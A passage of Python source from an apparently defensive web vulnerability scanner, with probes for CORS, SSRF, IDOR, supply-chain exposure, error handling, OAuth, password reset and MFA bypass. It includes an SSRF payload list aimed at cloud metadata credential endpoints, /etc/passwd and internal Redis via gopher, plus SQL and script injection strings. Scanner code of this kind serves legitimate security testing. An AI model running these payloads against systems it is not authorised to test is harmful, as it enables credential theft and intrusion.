                            level = VulnerabilityLevel.HIGH
                            details = "CORS allows null origin — sandbox iframe attacks possible"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"CORS correctly restricted. ACAO: {acao}"

                    except Exception as e:
                        status, level, details = TestStatus.ERROR, None, str(e)

                    results.append(TestResult(
                        id=test_id,
                        category="CORS Misconfiguration",
                        test_name=f"CORS {endpoint} ← {origin}",
                        status=status,
                        vulnerability_level=level,
                        target_url=urljoin(config.target_url, endpoint),
                        method="GET",
                        payload=f"Origin: {origin}",
                        response_code=getattr(resp, "status", None),
                        response_time=elapsed,
                        service_name="scanner",
                        details=details,
                        recommendations="Validate Origin against an explicit allowlist; never reflect arbitrary origins; never combine wildcard with credentials=true",
                    ))

        return results

    #--- SSRF ---

    async def _test_ssrf(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        results = []

        ssrf_payloads = [
            # Cloud metadata
            ("http://169.254.169.254/latest/meta-data/",          "AWS IMDSv1 metadata"),
            ("http://169.254.169.254/latest/meta-data/iam/",      "AWS IAM credentials"),
            ("http://metadata.google.internal/computeMetadata/v1/", "GCP metadata"),
            ("http://169.254.169.254/metadata/instance",          "Azure IMDS"),
            ("http://100.100.100.200/latest/meta-data/",          "Alibaba Cloud metadata"),
            # Internal services
            ("http://localhost/",                                  "SSRF localhost"),
            ("http://127.0.0.1/",                                  "SSRF 127.0.0.1"),
            ("http://0.0.0.0/",                                    "SSRF 0.0.0.0"),
            ("http://[::1]/",                                      "SSRF IPv6 loopback"),
            ("http://localhost:22/",                               "SSRF SSH port"),
            ("http://localhost:3306/",                             "SSRF MySQL port"),
            ("http://localhost:5432/",                             "SSRF PostgreSQL port"),
            ("http://localhost:6379/",                             "SSRF Redis port"),
            ("http://localhost:27017/",                            "SSRF MongoDB port"),
            ("http://localhost:8080/",                             "SSRF internal HTTP"),
            # Bypass techniques
            ("http://2130706433/",                                 "SSRF decimal IP (127.0.0.1)"),
            ("http://0x7f000001/",                                 "SSRF hex IP (127.0.0.1)"),
            ("http://127.1/",                                      "SSRF short IP"),
            ("http://127.0.1/",                                    "SSRF short IP variant"),
            ("http://[0:0:0:0:0:ffff:127.0.0.1]/",               "SSRF IPv6 mapped"),
            ("dict://localhost:6379/info",                         "SSRF Redis via dict://"),
            ("gopher://localhost:6379/_INFO",                      "SSRF Redis via gopher://"),
            ("file:///etc/passwd",                                 "SSRF file:// protocol"),
        ]

        ssrf_targets = [
            ("/api/fetch/",    "url",      "GET",  "query"),
            ("/api/proxy/",    "url",      "GET",  "query"),
            ("/api/request/",  "url",      "GET",  "query"),
            ("/api/webhook/",  "url",      "POST", "json"),
            ("/api/import/",   "url",      "POST", "json"),
            ("/api/preview/",  "url",      "GET",  "query"),
            ("/api/screenshot/","url",     "GET",  "query"),
            ("/api/pdf/",      "url",      "POST", "json"),
            ("/api/redirect/", "url",      "GET",  "query"),
            ("/api/load/",     "src",      "GET",  "query"),
            ("/api/image/",    "src",      "GET",  "query"),
        ]

        ic = config.get_intensity_config()
        if ic["max_payloads"]:
            ssrf_payloads = ssrf_payloads[: ic["max_payloads"]]

        async with SecurityHTTPClient(config) as client:
            for endpoint, field, method, inject_as in ssrf_targets:
                for ssrf_url, description in ssrf_payloads:
                    test_id = f"{scan_id}-ssrf-{uuid.uuid4().hex[:16]}"
                    resp = None
                    elapsed = 0.0
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(
                            method, endpoint, ssrf_url,
                            inject_as=inject_as, field_name=field,
                        )
                        elapsed = time.time() - t0
                        code = getattr(resp, "status", 0)
                        body = getattr(resp, "text_content", "").lower()

                        if code == 404:
                            status = TestStatus.PASSED
                            level = None
                            details = f"SSRF endpoint not found: {endpoint}"
                        elif code == 403 or "blocked" in body:
                            status = TestStatus.BLOCKED
                            level = None
                            details = f"SSRF attempt blocked: {description}"
                        elif any(i in body for i in [
                            "ami-id", "instance-id", "local-ipv4",
                            "iam/security-credentials",
                            "computemetadata", "metadata.google",
                            "root:x:", "daemon:x:",
                            "+ok", "-err",  # Redis
                            "postgresql", "mysql",
                        ]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"SSRF confirmed — internal service response returned: {description}"
                        elif code == 200 and len(body) > 50:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"SSRF possible — URL parameter accepted and returned content: {description}"
                        elif code in (200, 201) and len(body) == 0:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = f"SSRF possible — URL parameter accepted (blind): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"No SSRF indicator ({code}): {description}"

                    except Exception as e:
                        status, level, details = TestStatus.ERROR, None, str(e)

                    results.append(TestResult(
                        id=test_id,
                        category="SSRF",
                        test_name=f"{description} → {endpoint}",
                        status=status,
                        vulnerability_level=level,
                        target_url=urljoin(config.target_url, endpoint),
                        method=method,
                        payload=ssrf_url,
                        response_code=getattr(resp, "status", None),
                        response_time=elapsed,
                        service_name="scanner",
                        details=details,
                        recommendations="Validate and allowlist URLs; block private/loopback ranges; disable unused URL schemes; use a dedicated egress proxy",
                    ))

        return results

    #--- IDOR (Enhanced) ---

    async def _test_idor(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        results = []

        id_values = self.payload_db.get_idor_id_payloads()
        idor_endpoints = self.payload_db.get_idor_endpoints()
        ic = config.get_intensity_config()
        if ic["max_payloads"]:
            id_values = id_values[: ic["max_payloads"]]
        if ic["max_endpoints"]:
            idor_endpoints = idor_endpoints[: ic["max_endpoints"]]

        async with SecurityHTTPClient(config) as client:
            async def _probe_idor(endpoint_template, method, resource_type, sensitive_fields, obj_id):
                endpoint = endpoint_template.replace("{id}", obj_id)
                test_id = f"{scan_id}-idor-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    json_body = None
                    if method in ("PUT", "PATCH", "POST"):
                        json_body = {"test": "probe"}
                    resp = await client.make_async_request(
                        method, endpoint,
                        json_body=json_body,
                        inject_as="json" if json_body else "query",
                    )
                    elapsed = time.time() - t0
                    err = get_response_error(resp)
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    # Check for sensitive data exposure
                    found_sensitive = [f for f in sensitive_fields if f in body]
                    generic_sensitive = [k for k in [
                        "email", "phone", "address", "password", "token",
                        "secret", "ssn", "credit_card", "date_of_birth",
                        "salary", "bank_account", "api_key", "private_key",
                    ] if k in body]

                    if err:
                        status, level, details = TestStatus.ERROR, None, err
                    elif code in (401, 403):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Access correctly denied ({code}) for {resource_type} ID: {obj_id}"
                    elif code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Object not found (404) for {resource_type} ID: {obj_id}"
                    elif code == 405:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Method not allowed (405) for {method} {resource_type}"
                    elif code == 200 and (found_sensitive or generic_sensitive):
                        all_sensitive = list(set(found_sensitive + generic_sensitive))
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.HIGH
                        details = (
                            f"IDOR — sensitive data exposed for {resource_type} ID: {obj_id} "
                            f"at {endpoint}. Fields: {all_sensitive[:5]}"
                        )
                    elif code == 200 and method in ("PUT", "PATCH", "DELETE", "POST"):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.CRITICAL
                        details = (
                            f"IDOR — state-changing {method} accepted without ownership check "
                            f"for {resource_type} ID: {obj_id} at {endpoint}"
                        )
                    elif code == 200:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.MEDIUM
                        details = f"IDOR — {resource_type} accessible without ownership check for ID: {obj_id}"
                    elif code in (200, 201, 204) and method in ("DELETE", "POST"):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.CRITICAL
                        details = f"IDOR — destructive {method} accepted for {resource_type} ID: {obj_id}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Response {code} for {resource_type} ID: {obj_id}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                return TestResult(
                    id=test_id,
                    category="IDOR",
                    test_name=f"IDOR {method} {resource_type} [{obj_id[:20]}]",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=obj_id,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Enforce object-level authorization on every endpoint; "
                        "use indirect references (UUIDs); verify ownership server-side; "
                        "implement row-level security in database"
                    ),
                )

            # Build tasks for all combinations
            tasks = [
                _probe_idor(ep_template, method, resource_type, sensitive_fields, obj_id)
                for ep_template, method, resource_type, sensitive_fields in idor_endpoints
                for obj_id in id_values
            ]
            results = list(await asyncio.gather(*tasks))

        return results

    #--- A03:2025 Software Supply Chain Failures (NEW) ---

    async def _test_supply_chain(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        """
        Software Supply Chain testing (OWASP A03:2025):
        - Exposed dependency manifests (package.json, requirements.txt, etc.)
        - CI/CD configuration exposure
        - Infrastructure-as-Code leaks (Terraform state, Dockerfiles)
        - Known vulnerable component version detection in headers/responses
        - SBOM exposure
        """
        results = []
        ic = config.get_intensity_config()

        async with SecurityHTTPClient(config) as client:
            # --- 1. Dependency manifest exposure ---
            supply_chain_endpoints = self.payload_db.get_supply_chain_endpoints()
            if ic["max_endpoints"]:
                supply_chain_endpoints = supply_chain_endpoints[: ic["max_endpoints"]]

            for endpoint, description, indicators in supply_chain_endpoints:
                test_id = f"{scan_id}-supply-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request("GET", endpoint)
                    elapsed = time.time() - t0
                    err = get_response_error(resp)
                    if err:
                        raise ConnectionError(err)
                    code = getattr(resp, "status", 0)
                    raw_body = getattr(resp, "text_content", "")
                    body = raw_body.lower()

                    if code == 200 and ("package.json" in endpoint.lower() or "requirements" in endpoint.lower()):
                        extracted_pkgs = extract_packages_from_manifest(endpoint, raw_body)
                        if extracted_pkgs and (config.enabled_tools is None or "osv_api" in config.enabled_tools):
                            osv_hits = await query_osv_api(extracted_pkgs, timeout=float(config.timeout))
                            for hit in osv_hits:
                                pkg = hit["package"]
                                ids = [v["id"] for v in hit["vulns"] if v.get("id")]
                                results.append(TestResult(
                                    id=f"{scan_id}-supply-osv-{uuid.uuid4().hex[:10]}",
                                    category="Supply Chain",
                                    test_name=f"OSV.dev Advisory: {pkg['name']} {pkg['version']}",
                                    status=TestStatus.VULNERABLE,
                                    vulnerability_level=VulnerabilityLevel.HIGH,
                                    target_url=urljoin(config.target_url, endpoint),
                                    method="API",
                                    service_name="scanner",
                                    details=f"Exposed manifest dependency {pkg['name']}@{pkg['version']} has {len(ids)} OSV advisory(ies): {', '.join(ids[:5])}",
                                    evidence={"tool": "osv_api", "package": pkg, "advisories": ids},
                                    recommendations=f"Upgrade {pkg['name']} and block public access to {endpoint}.",
                                    metadata={"tool": "osv_api"},
                                ))

                    if code in (401, 403, 404):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Supply chain artifact not exposed ({code}): {description}"
                    elif code == 200 and indicators:
                        found = [p for p in indicators if p in body]
                        if found:
                            # Determine severity based on content type
                            if any(k in endpoint.lower() for k in [
                                "terraform", "tfstate", ".env", "credentials"
                            ]):
                                sev = VulnerabilityLevel.CRITICAL
                            elif any(k in endpoint.lower() for k in [
                                "docker", "ci.yml", "workflows", "jenkinsfile"
                            ]):
                                sev = VulnerabilityLevel.HIGH
                            elif any(k in endpoint.lower() for k in [
                                "lock", "package.json", "requirements"
                            ]):
                                sev = VulnerabilityLevel.MEDIUM
                            else:
                                sev = VulnerabilityLevel.LOW

                            status = TestStatus.VULNERABLE
                            level = sev
                            details = (
                                f"Supply chain exposure — {description} accessible at {endpoint}. "
                                f"Matched: {found[:3]}"
                            )
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"File accessible but no supply chain indicators: {description}"
                    elif code == 200:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.LOW
                        details = f"Supply chain file accessible at {endpoint}: {description}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Response {code} for {description}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Supply Chain",
                    test_name=f"Supply Chain: {description}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method="GET",
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Block access to dependency manifests, lockfiles, and CI/CD configs in production; "
                        "use .htaccess/nginx rules to deny access to dotfiles; "
                        "never expose terraform state or SBOM files publicly; "
                        "audit all dependencies for known CVEs"
                    ),
                ))

            # --- 2. Version detection in headers/responses ---
            version_patterns = self.payload_db.get_supply_chain_version_patterns()
            test_id = f"{scan_id}-supply-versions-{uuid.uuid4().hex[:16]}"
            resp = None
            elapsed = 0.0
            t0 = time.time()
            try:
                resp = await client.make_async_request("GET", "/")
                elapsed = time.time() - t0
                err = get_response_error(resp)
                if err:
                    raise ConnectionError(err)
                headers = {k.lower(): v.lower() for k, v in (getattr(resp, "headers", {}) or {}).items()}
                body = getattr(resp, "text_content", "").lower()

                vulnerable_versions = []
                for pattern, desc, severity in version_patterns:
                    # Check in headers
                    for header_key, header_val in headers.items():
                        if pattern in header_key or pattern in header_val:
                            vulnerable_versions.append((desc, severity))
                            break
                    # Check in body (for JS library versions)
                    if pattern in body:
                        vulnerable_versions.append((desc, severity))

                if vulnerable_versions:
                    # Use highest severity found
                    severity_order = {"critical": 4, "high": 3, "medium": 2, "low": 1}
                    max_sev = max(vulnerable_versions, key=lambda x: severity_order.get(x[1], 0))
                    sev_map = {
                        "critical": VulnerabilityLevel.CRITICAL,
                        "high": VulnerabilityLevel.HIGH,
                        "medium": VulnerabilityLevel.MEDIUM,
                        "low": VulnerabilityLevel.LOW,
                    }
                    status = TestStatus.VULNERABLE
                    level = sev_map.get(max_sev[1], VulnerabilityLevel.MEDIUM)
                    details = (
                        f"Vulnerable/outdated components detected: "
                        f"{', '.join(v[0] for v in vulnerable_versions[:5])}"
                    )
                else:
                    status = TestStatus.PASSED
                    level = None
                    details = "No known vulnerable component versions detected in headers/response"

            except Exception as e:
                status, level, details = TestStatus.ERROR, None, str(e)

            results.append(TestResult(
                id=test_id,
                category="Supply Chain",
                test_name="Vulnerable Component Detection",
                status=status,
                vulnerability_level=level,
                target_url=config.target_url,
                method="GET",
                response_code=getattr(resp, "status", None),
                response_time=elapsed,
                service_name="scanner",
                details=details,
                recommendations=(
                    "Keep all dependencies updated; use automated vulnerability scanning (Dependabot, Snyk); "
                    "remove version info from response headers; "
                    "implement a Software Bill of Materials (SBOM) process"
                ),
            ))

        return results

    #--- A10:2025 Mishandling of Exceptional Conditions (NEW) ---

    async def _test_error_handling(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        """
        Error handling / exceptional conditions testing (OWASP A10:2025):
        - Verbose stack traces / debug info in error responses
        - Unhandled exception type disclosure
        - Resource exhaustion error behavior
        - Inconsistent error responses (info leak)
        """
        results = []
        ic = config.get_intensity_config()

        error_payloads = self.payload_db.get_error_handling_payloads()
        disclosure_patterns = self.payload_db.get_error_disclosure_patterns()
        if ic["max_payloads"]:
            error_payloads = error_payloads[: ic["max_payloads"]]

        async with SecurityHTTPClient(config) as client:
            for description, endpoint, method, payload, trigger_type in error_payloads:
                test_id = f"{scan_id}-errh-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    kwargs = {}

                    if trigger_type == "missing_ct":
                        kwargs["raw_body"] = payload.encode() if payload else b""
                        kwargs["headers"] = {}  # No Content-Type
                    elif trigger_type == "long_header":
                        kwargs["headers"] = {"X-Custom-Header": "A" * 10000}
                    elif trigger_type == "invalid_accept":
                        kwargs["headers"] = {"Accept": "application/x-invalid-format-12345"}
                    elif trigger_type == "header_injection":
                        if "Accept" in description or "SQL" in description:
                            kwargs["headers"] = {"Accept": "' OR 1=1--"}
                        else:
                            kwargs["headers"] = {"Referer": "<script>alert(1)</script>"}
                    elif trigger_type == "ct_mismatch":
                        kwargs["raw_body"] = payload.encode() if payload else b""
                        kwargs["headers"] = {"Content-Type": "application/json"}
                    elif trigger_type in ("malformed", "empty", "type_mismatch", "depth_bomb",
                                          "large_payload", "partial", "binary"):
                        if payload:
                            kwargs["raw_body"] = payload.encode() if isinstance(payload, str) else payload
                        kwargs["headers"] = {"Content-Type": "application/json"}
                    elif trigger_type == "invalid_method":
                        # Will be handled by method parameter
                        pass

                    resp = await client.make_async_request(method, endpoint, **kwargs)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    # Check for verbose error disclosure
                    found_patterns = [p for p in disclosure_patterns if p in body]

                    if code == 500 and found_patterns:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.MEDIUM
                        details = (
                            f"Error handling failure — stack trace/debug info exposed for: "
                            f"{description}. Patterns: {found_patterns[:3]}"
                        )
                    elif code == 500 and len(body) > 500:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.LOW
                        details = (
                            f"Verbose 500 error — {len(body)} chars returned for: "
                            f"{description}. May contain sensitive info."
                        )
                    elif code == 500:
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.LOW
                        details = f"Unhandled exception (500) for: {description}"
                    elif found_patterns and code in (400, 404, 422):
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.MEDIUM
                        details = (
                            f"Error response leaks implementation details ({code}): "
                            f"{description}. Patterns: {found_patterns[:3]}"
                        )
                    elif code in (400, 404, 405, 413, 414, 415, 422):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Error handled gracefully ({code}): {description}"
                    elif code == 200 and trigger_type in ("overflow", "type_error", "boundary", "malformed"):
                        # Accepting obviously invalid input without error may indicate poor validation
                        status = TestStatus.VULNERABLE
                        level = VulnerabilityLevel.LOW
                        details = f"Invalid input accepted without error ({code}): {description}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Error condition handled ({code}): {description}"

                except Exception as e:
                    # Connection errors for resource exhaustion tests are expected
                    if trigger_type in ("large_payload", "depth_bomb"):
                        status = TestStatus.PASSED
                        level = None
                        details = f"Server correctly rejected resource exhaustion attempt: {description}"
                    else:
                        status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Error Handling",
                    test_name=f"Error Handling: {description[:50]}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=str(payload)[:80] if payload else trigger_type,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Return generic error messages in production (no stack traces); "
                        "implement global exception handlers; "
                        "log errors server-side, not client-side; "
                        "set resource limits (body size, header size, JSON depth); "
                        "return consistent error format across all endpoints"
                    ),
                ))

        return results

    #--- Authentication Flow Testing (NEW) ---

    async def _test_auth_flows(self, config: ScanConfig, scan_id: str) -> List[TestResult]:
        """
        Comprehensive authentication flow testing:
        - OAuth/OIDC misconfiguration (redirect_uri, state, scope)
        - Password reset flow bypass (token predictability, host poisoning, IDOR)
        - MFA bypass techniques
        - Session management abuse (fixation, JWT attacks, concurrent sessions)
        - User enumeration via auth responses
        """
        results = []
        ic = config.get_intensity_config()

        async with SecurityHTTPClient(config) as client:

            # --- 1. OAuth / OIDC bypass testing ---
            oauth_payloads = self.payload_db.get_oauth_bypass_payloads()
            if ic["max_payloads"]:
                oauth_payloads = oauth_payloads[: ic["max_payloads"]]

            for description, endpoint, method, headers, body, vuln_type in oauth_payloads:
                test_id = f"{scan_id}-auth-oauth-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    kwargs = {}
                    if headers:
                        kwargs["headers"] = headers
                    if isinstance(body, dict):
                        # Send as query params for GET, form for POST
                        if method == "GET":
                            kwargs["inject_as"] = "query"
                            # Build query string manually
                            from urllib.parse import urlencode
                            query_string = urlencode(body)
                            actual_endpoint = f"{endpoint}?{query_string}"
                            resp = await client.make_async_request(method, actual_endpoint, **kwargs)
                        else:
                            kwargs["raw_body"] = urlencode(body).encode() if isinstance(body, dict) else body.encode()
                            if "Content-Type" not in kwargs.get("headers", {}):
                                kwargs.setdefault("headers", {})["Content-Type"] = "application/x-www-form-urlencoded"
                            resp = await client.make_async_request(method, endpoint, **kwargs)
                    elif isinstance(body, str):
                        kwargs["raw_body"] = body.encode()
                        resp = await client.make_async_request(method, endpoint, **kwargs)
                    else:
                        resp = await client.make_async_request(method, endpoint, **kwargs)

                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    resp_body = getattr(resp, "text_content", "").lower()
                    resp_headers = getattr(resp, "headers", {}) or {}
                    location = resp_headers.get("location", resp_headers.get("Location", ""))

                    if code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"OAuth endpoint not found: {endpoint}"
                    elif vuln_type == "redirect_uri":
                        if code in (301, 302, 303, 307, 308) and "evil" in location.lower():
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = (
                                f"OAuth redirect_uri bypass — redirected to attacker domain: "
                                f"{description}. Location: {location[:100]}"
                            )
                        elif code == 200 and "evil" in resp_body:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"OAuth redirect_uri validation weak — attacker URI reflected: {description}"
                        elif code in (400, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = f"OAuth redirect_uri correctly rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"OAuth redirect_uri handled ({code}): {description}"
                    elif vuln_type == "missing_state":
                        if code in (200, 301, 302) and "state" not in resp_body and "state" not in location.lower():
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = (
                                "OAuth CSRF vulnerability — authorization proceeds without state parameter"
                            )
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = "OAuth state parameter handling OK"
                    elif vuln_type == "code_reuse":
                        if code == 200 and any(k in resp_body for k in ["access_token", "token", "refresh"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"OAuth code reuse — token issued for reused/expired code: {description}"
                        elif code in (400, 401, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = f"OAuth code reuse correctly rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"OAuth token exchange returned {code}: {description}"
                    elif vuln_type == "client_creds":
                        if code == 200 and any(k in resp_body for k in ["access_token", "token"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"OAuth default client credentials accepted — token issued: {description}"
                        elif code in (400, 401, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = f"OAuth client credentials rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"OAuth client_credentials returned {code}: {description}"
                    elif vuln_type == "scope_escalation":
                        if code in (200, 301, 302) and "admin" in resp_body:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"OAuth scope escalation — admin scope granted: {description}"
                        elif code in (400, 403):
                            status = TestStatus.PASSED
                            level = None
                            details = f"OAuth scope escalation rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"OAuth scope request returned {code}: {description}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"OAuth test returned {code}: {description}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Authentication Flow",
                    test_name=f"OAuth: {description[:50]}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=str(body)[:100] if body else None,
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Strictly validate redirect_uri against a registered allowlist; "
                        "require and validate state parameter; "
                        "invalidate authorization codes after single use; "
                        "use PKCE for public clients; restrict scopes per client"
                    ),
                ))

            # --- 2. Password reset flow testing ---
            reset_payloads = self.payload_db.get_password_reset_payloads()
            if ic["max_payloads"]:
                reset_payloads = reset_payloads[: ic["max_payloads"]]

            for description, endpoint, method, headers, body, vuln_type in reset_payloads:
                test_id = f"{scan_id}-auth-reset-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        method, endpoint,
                        raw_body=body.encode() if isinstance(body, str) else None,
                        headers=headers,
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    resp_body = getattr(resp, "text_content", "").lower()

                    if code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Password reset endpoint not found: {endpoint}"
                    elif vuln_type == "user_enum":
                        # Compare timing - but we can only check response difference
                        if code == 200:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.LOW
                            details = (
                                "User enumeration possible — password reset returns same response "
                                "for valid and invalid emails (check timing differences)"
                            )
                        elif code in (400, 422) and any(
                            k in resp_body for k in ["not found", "no user", "invalid email", "does not exist"]
                        ):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.MEDIUM
                            details = "User enumeration via password reset — different response for invalid email"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Password reset user enum check ({code})"
                    elif vuln_type == "weak_token":
                        if code == 200 and any(k in resp_body for k in ["success", "password changed", "reset"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"Password reset with weak/predictable token accepted: {description}"
                        elif code in (400, 401, 403, 422):
                            status = TestStatus.PASSED
                            level = None
                            details = f"Weak reset token correctly rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Reset token test returned {code}: {description}"
                    elif vuln_type == "token_reuse":
                        if code == 200 and any(k in resp_body for k in ["success", "changed", "reset"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = "Password reset token reuse — token not invalidated after use"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Token reuse rejected ({code})"
                    elif vuln_type == "host_poison":
                        if code == 200 and "evil" in resp_body:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = "Password reset host header poisoning — attacker domain in reset link"
                        elif code == 200:
                            status = TestStatus.PASSED
                            level = None
                            details = "Password reset accepted but host not reflected"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Host poisoning test returned {code}"
                    elif vuln_type == "email_inject":
                        if code == 200:
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.HIGH
                            details = f"Email parameter injection accepted: {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Email injection rejected ({code}): {description}"
                    elif vuln_type == "idor_reset":
                        if code == 200 and any(k in resp_body for k in ["success", "changed", "reset"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = f"IDOR on password reset — changed another user's password: {description}"
                        elif code in (400, 401, 403, 422):
                            status = TestStatus.PASSED
                            level = None
                            details = f"IDOR reset correctly rejected ({code}): {description}"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"IDOR reset test returned {code}: {description}"
                    elif vuln_type == "reset_request":
                        if code == 200:
                            status = TestStatus.PASSED
                            level = None
                            details = "Password reset endpoint active (baseline)"
                        else:
                            status = TestStatus.PASSED
                            level = None
                            details = f"Password reset returned {code}"
                    else:
                        status = TestStatus.PASSED
                        level = None
                        details = f"Password reset test returned {code}: {description}"

                except Exception as e:
                    status, level, details = TestStatus.ERROR, None, str(e)

                results.append(TestResult(
                    id=test_id,
                    category="Authentication Flow",
                    test_name=f"Password Reset: {description[:50]}",
                    status=status,
                    vulnerability_level=level,
                    target_url=urljoin(config.target_url, endpoint),
                    method=method,
                    payload=body[:80] if isinstance(body, str) else str(body)[:80],
                    response_code=getattr(resp, "status", None),
                    response_time=elapsed,
                    service_name="scanner",
                    details=details,
                    recommendations=(
                        "Use cryptographically random tokens (min 32 bytes); "
                        "expire tokens after single use and short TTL; "
                        "never trust Host header for reset links; "
                        "return identical responses for valid/invalid emails; "
                        "rate-limit password reset requests"
                    ),
                ))

            # --- 3. MFA bypass testing ---
            mfa_payloads = self.payload_db.get_mfa_bypass_payloads()
            if ic["max_payloads"]:
                mfa_payloads = mfa_payloads[: ic["max_payloads"]]

            for description, endpoint, method, headers, body, vuln_type in mfa_payloads:
                test_id = f"{scan_id}-auth-mfa-{uuid.uuid4().hex[:16]}"
                resp = None
                elapsed = 0.0
                t0 = time.time()
                try:
                    kwargs = {"headers": headers}
                    if body:
                        kwargs["raw_body"] = body.encode() if isinstance(body, str) else None

                    resp = await client.make_async_request(method, endpoint, **kwargs)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    resp_body = getattr(resp, "text_content", "").lower()

                    if code == 404:
                        status = TestStatus.PASSED
                        level = None
                        details = f"MFA endpoint not found: {endpoint}"
                    elif vuln_type == "skip_mfa" and code == 200:
                        if any(k in resp_body for k in ["profile", "email", "user_id", "username"]):
                            status = TestStatus.VULNERABLE
                            level = VulnerabilityLevel.CRITICAL
                            details = "MFA bypass — accessed protected resource with mfa_verified=false token"
                        else:
                            status = TestStatus.PASSED
                            level = None
